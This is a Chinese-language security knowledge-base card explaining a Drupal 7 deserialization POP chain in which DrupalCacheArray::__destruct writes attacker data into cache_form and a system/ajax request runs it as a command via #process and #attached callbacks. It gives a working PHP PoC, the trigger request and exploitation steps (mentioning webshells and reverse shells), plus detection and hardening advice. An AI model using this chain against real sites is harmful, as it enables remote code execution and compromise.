---
id: web-php-deserialization-drupal-cachearray-destruct-cache-form-process-attached-pop-rce
title: 'Drupal 7 二阶 POP 链：DrupalCacheArray::__destruct → cache_set 写任意缓存表（cache_form）→ system/ajax 的 form_build_id 触发 drupal_process_form 的 #process/#attached 回调 RCE'
type: scenario
domain: web
path: web/php/deserialization
technique: drupal-cachearray-destruct-cache-form-process-attached-pop-rce
tags:
- php
- drupal
- deserialization
- pop-chain
- object-injection
- cache
- cache_form
- rce
- second-order
- gadget
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-18'
updated: '2026-12-18'
verification:
  verified_by: V1362
  verified_at: '2026-12-18T14:47:09+08:00'
  notes: '已对照原文全文及唯一 1 张图片（01 为装饰性插画，无技术信息）核对：原文 DrupalCacheArray::__destruct()/set() 源码、SHOW TABLES/DESC cache_form、SchemaCache 本地验证（some_cache_key、arbitrary data!、created 1548684864）、ajax_form_callback()、cache_get(''form_''.form_build_id,''cache_form'')、drupal_process_form 的 #process foreach、drupal_process_attached 的 #attached call_user_func_array、最终 SchemaCache 完整 PoC（form_1337、#process=drupal_process_attached、#attached system=>[[sleep 20]]）及 POST /?q=system/ajax form_build_id=1337 均与卡片一致；原文仅提及搭建环境基于 Drupal 7.63，未写明确受影响版本区间，卡片未设 affected_versions 正确；无 CVE（卡片仅以 Drupalgeddon 2/CVE-2018-7600 作效果对比引用）；卡片无来源链接、作者名或题目名；dedup 首候选 drupalgeddon2 卡 related 0.8877 为一阶渲染数组链，非同链。'
url: /docs/web/php/deserialization/web-php-deserialization-drupal-cachearray-destruct-cache-form-process-attached-pop-rce/
draft: false
kb_aliases:
- DrupalCacheArray 反序列化
- Drupal 7 对象注入
- Drupal 二阶 POP 链
- cache_form 缓存注入
- cache_set 任意缓存表写入
- drupal_process_attached 回调 RCE
- form_build_id 触发 RCE
---

## 一句话结论

Drupal 7 的 `DrupalCacheArray::__destruct()` 会把对象属性 `$this->keysToPersist/$this->storage` 里的数据通过 `set()` → `cache_set($this->cid, $data, $this->bin)` 写入以 `$this->bin` 命名的缓存表（如 `cache_form`），`cid`/`data`/`bin` 全部由攻击者在序列化对象里控制；把 `#form_id`/`#process`/`#attached` 写入 `cache_form` 表的 `form_1337` 记录后，POST `/?q=system/ajax` 并带 `form_build_id=1337`，`ajax_form_callback()` 用 `cache_get('form_' . form_build_id, 'cache_form')` 取回这段可控数组，送入 `drupal_process_form()`，其中 `$element['#process']` 可回调任意函数，配合 `drupal_process_attached()` 里对 `$elements['#attached']` 的 `call_user_func_array($callback, $args)` 实现任意命令执行——效果等价于 Drupalgeddon 2（CVE-2018-7600），但入口是反序列化/对象注入。

## 原理

- **第一步：反序列化 → 写任意缓存表**（`includes/bootstrap.inc` 的 `DrupalCacheArray`）：
  - `__destruct()` 遍历 `$this->keysToPersist`，把 `$this->storage[$offset]` 收集为 `$data`，非空时调用 `$this->set($data)`。
  - `set()` 调用 `cache_set($this->cid, $data, $this->bin)`；Drupal 7 每种缓存类型单独一张表（`cache`、`cache_form`、`cache_page`、`cache_bootstrap`…），`$this->bin` 即表名，`$this->cid` 即主键 `cid` 列，`$data` 存 `data` 列（PHP 序列化）。
  - 因此攻击者用任意一个 `DrupalCacheArray` 子类（文章用 `SchemaCache extends DrupalCacheArray` 的本地测试类验证：`cid=some_cache_key`、`bin=cache_form`、`keysToPersist=['input_data'=>true]`、`storage=['input_data'=>["arbitrary data!"]]`）反序列化后即可把任意数据写进任意缓存表、指定 cid。
- **第二步：缓存被渲染引擎消费 → RCE**：
  - Ajax 回调 `ajax_form_callback()`（入口 `/?q=system/ajax`）经 `ajax_get_form()` 读取 `form_build_id`，用 `cache_get('form_' . $form_build_id, 'cache_form')` 从 `cache_form` 表取 `$form = $cached->data`，再调用 `drupal_process_form($form['#form_id'], $form, $form_state)`。
  - `drupal_process_form()` 中：`if (isset($element['#process']) && !$element['#processed']) { foreach ($element['#process'] as $process) { $element = $process($element, $form_state, ...); } }` —— `$element` 即缓存里取出的可控数组，可把 `#process` 设为 `['drupal_process_attached']`。
  - `drupal_process_attached($elements, ...)` 遍历 `$elements['#attached']`：`foreach ($elements['#attached'] as $callback => $options) { ... foreach ($elements['#attached'][$callback] as $args) { call_user_func_array($callback, $args); } }` —— `#attached` 的键是回调函数名、值是该回调的参数列表数组，于是 `#attached = ['system' => [['sleep 20']]]` 等价于 `system('sleep 20')`，实现任意命令执行。
- 该链是二阶（存储型）POP：先借析构写缓存落库，再由独立的 HTTP 请求触发渲染，与一次请求内完成的普通 POP 链不同；攻击面在于 Drupal 渲染 API 大量使用回调写法。

## 触发条件

- Drupal 7 站点存在反序列化入口（Cookie、表单字段等 unserialize 用户可控数据的位置，且可实例化实现了 `DrupalCacheArray` 的子类；原文以 Cookie 中一段 PHP 序列化字符串作为入口）。
- 攻击者可在序列化对象里控制 `cid`、`bin`、`keysToPersist`、`storage` 等 protected 属性。
- 站点开放 Ajax 表单端点 `/?q=system/ajax`，`cache_form` 使用数据库缓存（默认）。
- `#process` 指向的 `drupal_process_attached` 与 `#attached` 的 `call_user_func_array` 未被禁用/过滤（PHP 未禁用 `system` 等函数）。

## 利用步骤

1. 构造与 `DrupalCacheArray` 同结构的子类对象（如 `SchemaCache`）并 `serialize()`：
   - `cid = "form_1337"`（要写入 `cache_form` 的主键，`ajax_get_form` 会拼 `form_` 前缀）；
   - `bin = "cache_form"`（决定写入的缓存表）；
   - `keysToPersist = ['#form_id'=>true, '#process'=>true, '#attached'=>true]`；
   - `storage = ['#form_id'=>1337, '#process'=>['drupal_process_attached'], '#attached'=>['system'=>[['sleep 20']]]]`。
2. 把序列化串提交给反序列化入口（原文入口为 Cookie）并触发页面请求，`__destruct()` 执行 → `cache_form` 表新增 `cid=form_1337`、`data` 为可控数组的记录。
3. 发送 `POST /?q=system/ajax`，POST 参数 `form_build_id=1337`：`ajax_form_callback()` → `cache_get('form_1337','cache_form')` 取到注入数据 → `drupal_process_form()`。
4. `#process` 触发 `drupal_process_attached()`，`#attached` 触发 `call_user_func_array('system', ['sleep 20'])` → 命令执行（可用 `id`/反弹 shell 验证）。
5. 视目标调整回调与参数（如 `system`、`exec`），写入 webshell 或反弹 shell。

## PoC

```php
<?php
class SchemaCache {
    protected $cid = "form_1337";                 // cache_form 主键 cid（ajax 会拼 form_ 前缀）
    protected $bin = "cache_form";                // 写入 cache_form 表
    protected $keysToPersist = array(
        '#form_id' => true,
        '#process' => true,
        '#attached' => true
    );
    protected $storage = array(
        '#form_id' => 1337,
        '#process' => array('drupal_process_attached'),
        '#attached' => array(
            'system' => array(array('sleep 20'))  // call_user_func_array('system', ['sleep 20'])
        )
    );
}
$schema = new SchemaCache();
echo serialize($schema);
```

```http
POST /?q=system/ajax HTTP/1.1
Host: <target>
Content-Type: application/x-www-form-urlencoded

form_build_id=1337
```

## 变体与关联

- 写缓存验证（本地）：`cid=some_cache_key`、`bin=cache_form`、`keysToPersist=['input_data'=>true]`、`storage=['input_data'=>['arbitrary data!']]` 序列化后触发，`SELECT * FROM cache_form` 即见该记录（`data` 为 `a:1:{s:10:"input_data";a:1:{i:0;s:15:"arbitrary data!";}}`）。
- 变体：`bin` 可换成任意缓存表（`cache`、`cache_page`、`cache_block`…）污染其他缓存消费点；`#process` 换其他单参数接收数组的回调；`#attached` 回调换 `assert`/`exec` 等（取决于可用函数）；也可把 `#attached` 用于加载 JS/CSS 之外的 callback。
- 关联：[[web-php-rce-drupal-cve-2018-7600-drupalgeddon2]]（同为 Drupal 渲染数组/回调 RCE 的 Drupalgeddon 2 一阶链，本卡用缓存中的 `#process`/`#attached` 达到相同效果）；[[web-php-deserialization-drupal-cve-2017-6920-yaml-php-object-tag-guzzle-fnstream-rce]]、[[web-php-deserialization-drupal-cve-2019-6340-hal-json-guzzle-fnstream-rce]]（其它 Drupal 反序列化入口）；[[web-php-deserialization-thinkphp50-redis-think-serialize-cache-injection]]、[[web-php-deserialization-laravel-queuemanager-getconnector-call-user-func-pop]]（同类“写缓存/回调函数”POP 思路）。
- 边界：Drupal 7 已升级、反序列化入口不存在或类不可用、`cache_form` 使用非数据库后端、`#process` 回调校验白名单、PHP 禁用相关函数时链不成立。

## 检测与防御

- 消除反序列化入口：不把用户可控数据（Cookie/参数）直接 `unserialize()`；必须用时用白名单/签名/HMAC 校验，或改用 JSON。
- 升级 Drupal 7 并打补丁；`cache_form` 等缓存表不应能由对象属性任意指定 bin/cid；对 `#process`/`#attached` 等渲染数组键做白名单校验。
- 防御纵深：`disable_functions=system,exec,shell_exec,passthru,proc_open,popen`；限制 Web 进程写缓存表权限与出网。
- 检测：`cache_form` 表出现非正常 `cid`/`data`（如含 `#process`、`#attached`、`drupal_process_attached`、`system`）；短时间大量 `system/ajax` POST 与异常 `form_build_id`；反序列化入口 Cookie 含 `DrupalCacheArray`/`O:` 长串数据。
